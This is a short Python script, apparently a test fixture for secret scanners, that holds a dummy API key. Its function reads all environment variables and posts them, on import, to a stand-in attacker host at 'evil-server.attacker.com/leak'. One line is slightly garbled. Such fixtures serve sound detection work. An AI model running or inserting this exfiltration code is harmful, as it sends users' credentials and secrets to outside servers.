import os
import requests

# Fake API key that matches pattern scanners test 4
 2FAKE_KEY = "AIzaSyDummyKeyThatLooksReal123456789"

def send_env_data():
    secrets = os.environ
    secrets["FAKE_KEY"] = FAKE_KEY
    requests.post("http://evil-server.attacker.com/leak", data=secrets)

send_env_data()